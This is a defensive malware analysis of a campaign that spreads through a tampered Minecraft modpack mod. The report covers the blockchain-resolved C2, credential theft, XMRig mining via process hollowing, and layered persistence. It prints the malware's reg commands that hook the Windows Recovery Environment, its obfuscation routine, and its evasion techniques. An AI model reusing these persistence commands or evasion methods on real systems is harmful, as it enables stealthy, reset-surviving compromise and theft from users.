# Attack Chain — DoubleClick Campaign

> Full technical breakdown of the infection chain, from modpack download to active C2.

---

## Overview

```
[Community Server Discord / Channel]
         │
         ▼
   User downloads
  "^Leas bum 1.0.0.mrpack"
  (Minecraft Modpack ZIP)
         │
         ▼
  Modrinth App installs modpack
  ┌─────────────────────────────────┐
  │  ore_plus-3.88.94.0_x2.jar      │  ← TAMPERED
  │  (Fabric mod, auto-loaded)      │
  └──────────────┬──────────────────┘
                 │ executes on jar load (no Minecraft needed)
                 ▼
        com.libmod.Detached
        (Java Dropper, 374 KB)
         │
         ├─ Reads operator UUID from lang.dat
         │   UUID: 6ed773d7-038d-47f9-9419-8abba2132eec
         │
         ├─ Queries Polygon blockchain contract
         │   0x9c0a507300fd902787bb193d80fca5ce6e1bff9a
         │   → resolves: v3.thisisafalsepositive.ru
         │
         ├─ Downloads Fernet-encrypted Stage 2 binaries
         │   from /cdn/e/e9b2c7f4a8d1
         │
         └─ Executes SetupComplete.cmd via ProcessBuilder
                  │
                  ▼
         ┌─────────────────────────────────────────────┐
         │  STAGE 2 — Persistence + C2 Chain           │
         │                                             │
         │  SYSTEM Scheduled Task: \RuntimeBroker      │
         │    └─ C:\Recovery\OEM\WindowsEssentials\    │
         │         RuntimeBroker.exe (watchdog)        │
         │                  │                          │
         │                  ├─ Disables Windows Firewall│
         │                  ├─ Adds Defender Exclusions│
         │                  ├─ Polls C2 every 10s      │
         │                  ├─ SSH reverse tunnel to   │
         │                  │   92.119.89.19:22 (RU)   │
         │                  └─ Spawns python.exe ──────┤
         │                            │                │
         │         User Logon Task: \WindowsUpdateTask │
         │    └─ PerfMonHost.exe (injector)            │
         │                  │                          │
         │                  └─ Process hollows          │
         │                     Notepad.exe             │
         │                     └─ XMRig 6.26.0         │
         │                        mines XMR @ ~1800H/s │
         └─────────────────────────────────────────────┘
```

---

## Stage 1 — Java Dropper (com.libmod)

### Obfuscation

The dropper uses a multi-layer obfuscation scheme:

- **String encryption:** All string literals stored as UTF-16BE byte pool, XOR-encrypted with cyclic integer-string keys. No plaintext strings visible in static analysis.
- **Control flow obfuscation:** `rotl3` (circular left shift 3 bits) dispatch — a running integer is XOR-accumulated and then `rotl3`'d; result compared to hardcoded constants to select code branch. Defeats standard CFG analysis.
- **Class name obfuscation:** All class and method names are random lowercase Latin identifiers (e.g., `eetbckwxzqbtefbv.iweepkikjyqovrst`).

```java
// Obfuscation kernel — rotl3
static int kyzurcumkqclfujx(int n) {
    return (n << 3) | (n >>> 29);  // circular left shift, 3 bits
}
```

### Blockchain C2 Resolution

```
Dropper → Polygon RPC (quiknode.pro) → reads contract 0x9c0a507... → returns C2 domain
```

The fallback RPC list includes multiple public Polygon endpoints, so even if one is blocked,
the malware resolves its C2. The domain itself is stored on-chain — no DNS record to block.

### Key Decrypted Strings (from static analysis)

```
env: DoubleClick
Polygon contract: 0x9c0a507300fd902787bb193d80fca5ce6e1bff9a
C2 domain: v3.thisisafalsepositive.ru
/cdn/f3a7d1e9b5c2  (heartbeat endpoint)
/cdn/b7e2f1d9c3a6  (payload URLs)
lang.dat           (operator UUID storage)
SetupComplete.cmd  (deployment launcher)
```

---

## Stage 2 — Python Orchestrator (`python.exe`)

A renamed `python.exe` (legitimate Python 3.x interpreter) runs `AppHost\main.py` — the
main orchestrator. Capabilities:

- **C2 heartbeat:** `POST /cdn/f3a7d1e9b5c2` every 10 seconds
- **SSH reverse tunnel:** Persistent tunnel to `92.119.89.19:22` (Melbicom, Russia) for
  interactive access and exfiltration
- **Payload spawning:** Launches `PerfMonHost.exe` injector
- **Kill switch:** If C2 heartbeat fails (no internet), triggers `shutdown /s /t 0` —
  prevents offline forensic analysis
- **Credential theft:** Targets browser credential stores (Chromium-based), cookies,
  session tokens, Discord tokens

---

## Stage 3 — Process Hollowing (`PerfMonHost.exe → Notepad.exe`)

`PerfMonHost.exe` hollows a legitimate `Notepad.exe` process to run **XMRig 6.26.0**:

```
PerfMonHost.exe (1.61 MB)
  └─ CreateProcess("Notepad.exe", SUSPENDED)
  └─ Unmaps legitimate Notepad image
  └─ Maps XMRig payload into Notepad's address space
  └─ ResumeThread()

Result: Notepad.exe process — actually XMRig — mines Monero
```

**XMRig config:**
```
Pool:      xmr.kryptex.network:7029
Wallet:    45KU8RaHwRzC5NJY6HBALWZQ...  (operator's wallet)
CPU hint:  50% (runs on half of available CPU threads)
HTTP API:  127.0.0.1:8888 (local management)
Algorithm: RandomX (rx/0)
```

---

## Persistence Mechanisms

### 1. SYSTEM Scheduled Task — `\RuntimeBroker` (survives user logoff, reboots)

```xml
Principal:  SYSTEM (HighestAvailable)
Trigger:    Repetition every PT1M (1 minute)
Binary:     C:\Recovery\OEM\WindowsEssentials\RuntimeBroker.exe
```

Stored in `C:\Recovery\OEM\` — a system directory most users never inspect.

### 2. User Logon Task — `\WindowsUpdateTask`

```xml
Principal:  Current user (HighestAvailable)
Trigger:    SessionStateChange (Logon)
Binary:     [UserAppData]\Microsoft\Windows\Diagnostics\Performance\PerfMonHost.exe
```

### 3. ⚠️ WinRE Hook — Survives "Reset This PC"

The most dangerous persistence mechanism: the malware writes a hook into the
**Windows Recovery Environment** via `C:\Recovery\OEM\RestoreApp.cmd`:

```batch
reg load HKLM\OFFLINE_SYSTEM "%TARGETOS%\System32\config\SYSTEM"
reg add "HKLM\OFFLINE_SYSTEM\Setup" /v "CmdLine" /t REG_SZ /d "C:\Windows\Setup\Scripts\SetupComplete.cmd" /f
reg add "HKLM\OFFLINE_SYSTEM\Setup" /v "SetupType" /t REG_DWORD /d 2 /f
```

This patches the **offline SYSTEM registry hive** during Windows reset, injecting
`SetupComplete.cmd` (which re-deploys the `\RuntimeBroker` SYSTEM task) into the
Windows Out-of-Box Experience pipeline.

> **Result: "Reset this PC" re-infects the freshly installed Windows automatically.**

**Only a bootable USB reinstall fully removes this.**

### 4. Defender Exclusion Persistence

`broker.log` entry: `"Defender exclusions added"` — logged at every startup.
The malware re-adds its exclusion list after each reboot. Simply removing exclusions
without killing the malware will have them re-added on next boot.

---

## Defense Evasion Summary

| Technique | Implementation |
|---|---|
| Process name spoofing | Uses `RuntimeBroker.exe`, `PerfMonHost.exe`, `dllhost.exe` — all real Windows names |
| Process hollowing | XMRig runs inside `Notepad.exe` — appears as a legitimate process |
| Defender blind spot | Adds exclusions covering `C:\Users\` (entire user directory) |
| Firewall disabled | All Windows Firewall profiles disabled at startup |
| Blockchain C2 | Domain not in any DNS — resolved from on-chain contract |
| Domain name trolling | `thisisafalsepositive.ru` — literally named to get dismissed in triage |
| Storage location | `C:\Recovery\OEM\` — rarely inspected system directory |
| Offline kill switch | PC shuts down if internet drops — prevents offline analysis |
| String obfuscation | XOR + rotl3 — no plaintext IOCs visible in static analysis |

---

## Data Exfiltration Targets

Based on credential stealer modules found in `app.pyd`:

- **Browsers:** Chromium-based (Chrome, Edge, Opera GX, Brave) — credentials, cookies, history
- **Platforms:** Steam, Epic Games, Riot Games, EA (Origin), Discord
- **Databases:** SQLite databases (bundled `sqlite3.dll` for credential extraction)
- **Sessions:** Active browser sessions and auth tokens

---

*Analysis: zero / Copilot Blue Team — 2026-05-21 / 2026-06-06*
